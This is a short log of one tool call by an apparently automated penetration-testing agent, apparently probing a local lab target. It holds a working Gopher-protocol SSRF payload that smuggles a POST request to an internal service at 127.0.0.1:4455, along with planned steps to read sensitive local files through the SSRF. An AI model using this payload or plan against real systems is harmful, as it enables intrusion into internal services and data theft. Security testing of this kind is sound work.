# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if Gopher protocol can bypass restrictions and access /sku_process with POST data","directly_call_identifier":"probe_sku_process_via_gopher","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=gopher://127.0.0.1:4455/_POST%20/sku_process%20HTTP/1.1%0D%0AHost:%20127.0.0.1:4455%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0AContent-Length:%2038%0D%0A%0D%0Asku=test123\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"content":"探测 /sku_process 接口需要的 POST 参数或文件上传参数","id":"probe_sku_process_params","op":"doing"},{"content":"尝试通过 sku_url.php 访问本地敏感文件，确认 SSRF 能否读取本地文件","id":"test_local_file_ssrf","op":"doing"}]}
```

